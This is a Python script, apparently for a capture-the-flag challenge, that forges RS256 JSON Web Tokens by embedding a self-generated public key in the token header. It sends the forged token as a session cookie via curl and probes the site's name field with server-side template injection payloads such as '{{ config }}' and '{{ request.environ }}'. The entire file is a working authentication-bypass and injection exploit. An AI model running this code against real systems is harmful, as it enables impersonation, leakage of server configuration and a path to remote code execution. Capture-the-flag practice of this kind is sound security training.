#!/usr/bin/env python3
"""Probe for SSTI / reflection in the name field after authenticated render on /."""
import base64, json, subprocess
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

def make(payload):
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    h_b64 = b64url(h); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

URL = 'https://paper-trail-f50b12dac0fe793c.tjc.tf'
base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X",
        "name":"X","role":"visitor","iat":1779007434,"nbf":1779007434,"exp":1799999999}

# Test Jinja2 SSTI on name field
payloads = [
    '{{7*7}}',
    '{{ 7 * 7 }}',
    '${7*7}',
    '<%= 7*7 %>',
    '{{ config }}',
    '{{ request.environ }}',
    '{% raw %}',
    '{{ get_flashed_messages.__globals__ }}',
    'aaaa{{ 5+5 }}zzzz',
]
for pld in payloads:
    p = dict(base); p['name'] = pld
    token = make(p)
    r = subprocess.run(['curl','-sL','-m','8', f'{URL}/', '-A','Mozilla/5.0', '-b', f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    body = r.stdout
    idx = body.find('<h2>')
    end = body.find('</h2>', idx)
    reflected = body[idx+4:end] if (idx > 0 and end > idx) else '?'
    marker = ''
    if '49' in reflected and ('7' not in reflected.replace('49','')): marker = ' <<< 7*7 evaluated!'
    elif '10' in reflected and 'aaaa' in reflected: marker = ' <<< 5+5 evaluated!'
    print(f'name={pld!r:40s} -> reflected={reflected!r}{marker}')
